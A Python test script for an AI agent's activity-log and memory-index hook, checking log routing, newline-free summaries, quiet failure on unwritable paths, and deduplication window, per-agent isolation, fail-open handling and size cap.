# THE EXACT SHAPE THAT FLOODED IT, taken verbatim from a captured row. It is state-changing, so
# it is still recorded -- but into the log, and never into the searchable memory index.
NOISE = (
    'export SP=/tmp/claude-1000/-home-neon-x/scratchpad; '
    'python3 -c "import json"; '
    'curl -s -H @$SP/hdr.txt -X POST "http://localhost:3420/api/kanban/34f1ca0c/move" '
    '-H \'Content-Type: application/json\' -d \'{"status":"in_progress"}\''
)
if amc._destination('Bash', {'command': NOISE}, {}) != 'log':
    FAILURES.append('FAIL [noise]: the flooding shape must go to the log, not the memory index')

# A scratchpad temp file is not a memory either.
if amc._destination('Write', {'file_path': '/tmp/claude-1000/x/scratchpad/msg.txt'}, {}) != 'log':
    FAILURES.append('FAIL [noise]: a scratchpad Write must go to the log, not the memory index')

# A multi-line command must never reach a summary with its newlines intact: a one-line row
# carrying embedded newlines is precisely the "raw dump" this card removed.
s = amc._build_summary('Bash', {'command': 'cd /some/dir\nsome-unrecognised-tool --flag\nmore'}, {})
if '\n' in s:
    FAILURES.append(f'FAIL [summary]: newline survived into a summary: {s!r}')

# The log appender must write a parseable JSONL line and must never raise.
import tempfile  # noqa: E402

_real_root = amc._project_root
try:
    with tempfile.TemporaryDirectory() as _tmp:
        amc._project_root = lambda: _tmp  # type: ignore[assignment]
        amc._append_activity_log('backend', 'Bash', 'git commit -m "x"')
        _log = os.path.join(_tmp, 'store', 'activity-log', 'backend.jsonl')
        if not os.path.exists(_log):
            FAILURES.append('FAIL [log]: the activity log file was not created')
        else:
            _line = json.loads(open(_log, encoding='utf-8').read().strip())
            if _line.get('summary') != 'git commit -m "x"' or _line.get('tool') != 'Bash':
                FAILURES.append(f'FAIL [log]: unexpected log line: {_line!r}')
finally:
    amc._project_root = _real_root  # type: ignore[assignment]

# An unwritable destination must be swallowed, never raised at the agent.
try:
    amc._project_root = lambda: '/proc/nonexistent-and-unwritable'  # type: ignore[assignment]
    amc._append_activity_log('backend', 'Bash', 'x')
except Exception as exc:  # pragma: no cover -- the point is that this branch is unreachable
    FAILURES.append(f'FAIL [log]: appender raised instead of failing quietly: {exc!r}')
finally:
    amc._project_root = _real_root  # type: ignore[assignment]

# ---------------------------------------------------------------------------
# Card 3bcc1242 part 2: dedup-before-write on the memory-index path (NOT the log above, which
# stays a raw, non-deduplicated trace by design).
# ---------------------------------------------------------------------------

try:
    with tempfile.TemporaryDirectory() as _tmp:
        amc._project_root = lambda: _tmp  # type: ignore[assignment]

        # A brand-new summary is never a duplicate.
        if amc._is_recent_duplicate('backend', 'Bash: git commit foo', 1_000_000):
            FAILURES.append('FAIL [memdedup]: a never-seen summary was reported as a duplicate')

        # Record it, then the SAME summary shortly after IS a duplicate...
        amc._record_memdedup('backend', 'Bash: git commit foo', 1_000_000)
        if not amc._is_recent_duplicate('backend', 'Bash: git commit foo', 1_000_100):
            FAILURES.append('FAIL [memdedup]: an identical summary inside the window was not caught')

        # ...but a DIFFERENT summary is not affected by it.
        if amc._is_recent_duplicate('backend', 'Bash: git commit bar', 1_000_100):
            FAILURES.append('FAIL [memdedup]: a different summary was wrongly flagged as a duplicate')

        # ...and a DIFFERENT agent's dedup state is independent (separate file per agent_id).
        if amc._is_recent_duplicate('cybersec', 'Bash: git commit foo', 1_000_100):
            FAILURES.append('FAIL [memdedup]: dedup state leaked across agents')

        # Past the window, the same summary is fresh again -- a genuinely later recurrence of the
        # same action must still earn its own row, not be silently eaten forever.
        far_future = 1_000_000 + amc._MEMDEDUP_WINDOW_SECONDS + 1
        if amc._is_recent_duplicate('backend', 'Bash: git commit foo', far_future):
            FAILURES.append('FAIL [memdedup]: a summary outside the window was still reported as a duplicate')
finally:
    amc._project_root = _real_root  # type: ignore[assignment]

# Fail OPEN: an unreadable dedup-state file (as opposed to merely-absent, the case above) must
# never be treated as "everything is a duplicate" -- that would silently drop genuine entries.
try:
    with tempfile.TemporaryDirectory() as _tmp:
        amc._project_root = lambda: _tmp  # type: ignore[assignment]
        _bad_path = amc._memdedup_path('backend')
        os.makedirs(os.path.dirname(_bad_path), exist_ok=True)
        with open(_bad_path, 'w') as f:
            f.write('{not valid json')
        if amc._is_recent_duplicate('backend', 'anything', 2_000_000):
            FAILURES.append('FAIL [memdedup]: a corrupt state file was treated as fail-CLOSED (dropped a genuine entry)')
finally:
    amc._project_root = _real_root  # type: ignore[assignment]

# The state file must be capped, not grow without bound -- same reasoning as the activity log.
try:
    with tempfile.TemporaryDirectory() as _tmp:
        amc._project_root = lambda: _tmp  # type: ignore[assignment]
        for i in range(amc._MEMDEDUP_MAX_ENTRIES + 50):
            amc._record_memdedup('backend', f'summary-{i}', 3_000_000 + i)
        with open(amc._memdedup_path('backend')) as f:
            _stored = json.load(f)
        if len(_stored) > amc._MEMDEDUP_MAX_ENTRIES:
            FAILURES.append(f'FAIL [memdedup]: state file grew past the cap: {len(_stored)} entries')
        # The MOST RECENT entry must survive the prune (oldest-evicted, not newest).
        if f'summary-{amc._MEMDEDUP_MAX_ENTRIES + 49}' not in _stored:
            FAILURES.append('FAIL [memdedup]: the prune evicted the newest entry instead of the oldest')
finally:
    amc._project_root = _real_root  # type: ignore[assignment]

# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

if FAILURES:
    for f in FAILURES:
        print(f, file=sys.stderr)
    sys.exit(1)

# COUNTED, not asserted from memory (card 5472cfa9). This line used to read `30 - len(FAILURES)`,
# a literal: it printed "30 checks passed" whatever the file actually contained, so adding or
# deleting checks never changed the number. A self-test that misreports its own coverage is the
# wrong thing to trust while auditing a redaction path.
print(f'OK: all {CHECKS} redaction/filter checks + the inline assertions passed (0 failures)')
sys.exit(0)
